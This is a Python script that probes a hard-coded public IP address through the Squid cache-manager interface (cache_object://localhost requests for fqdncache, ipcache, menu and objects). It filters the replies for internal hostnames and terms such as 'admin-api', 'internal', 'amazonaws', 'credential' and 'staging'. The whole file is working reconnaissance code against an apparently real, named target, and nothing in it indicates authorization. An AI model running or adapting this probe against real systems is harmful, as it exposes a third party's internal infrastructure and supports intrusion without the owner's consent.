import socket, re

BUD = [3600]
def out(s):
    if BUD[0] <= 0:
        return
    s2 = s[:BUD[0]]
    print(s2, flush=True)
    BUD[0] -= len(s2) + 1

def raw(ip, port, payload, timeout=6, cap=80000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        return (ls[0].decode('latin1', 'replace') if ls else ''), b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], b''

def co(action):
    return raw('3.33.252.102', 80,
               ('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nAccept: */*\r\nConnection: close\r\n\r\n' % action).encode())

def dechunk(b):
    t = b.decode('latin1', 'replace')
    outl = []; i = 0
    while i < len(t):
        j = t.find('\r\n', i)
        if j < 0:
            outl.append(t[i:]); break
        hx = t[i:j].strip()
        try:
            n = int(hx, 16)
        except Exception:
            outl.append(t[i:]); break
        if n == 0:
            break
        outl.append(t[j + 2: j + 2 + n]); i = j + 2 + n + 2
    return ''.join(outl)

PAT = re.compile(r'(rewardgateway|rewardgate|retailmeta|admin-api|internal|\.elb\.|amazonaws|supplier|credential|wellbeing|prod|staging|gateway|voucher|ecode)', re.I)

for label, act in [('FQDNCACHE', 'fqdncache'), ('IPCACHE', 'ipcache')]:
    st, b = co(act)
    t = dechunk(b)
    lines = [l.rstrip('\r') for l in t.split('\n')]
    m = [l for l in lines if PAT.search(l)]
    out('== %s == st=%s len=%d lines=%d matches=%d' % (label, st[:14], len(t), len(lines), len(m)))
    for l in m[:40]:
        out('%s %s' % (label[:2], l[:130]))

out('== MENU filtered ==')
st, b = co('menu')
t = dechunk(b)
ml = [l.rstrip('\r') for l in t.split('\n') if any(k in l.lower() for k in ('config', 'log', 'peer', 'server', 'manager'))]
for l in ml[:25]:
    out('MN ' + l[:120])

out('== OBJECTS ==')
st, b = co('objects')
t = dechunk(b)
out('OBJ %s len=%d %s' % (st[:14], len(t), t.replace('\n', ' | ')[:500]))
out('END')
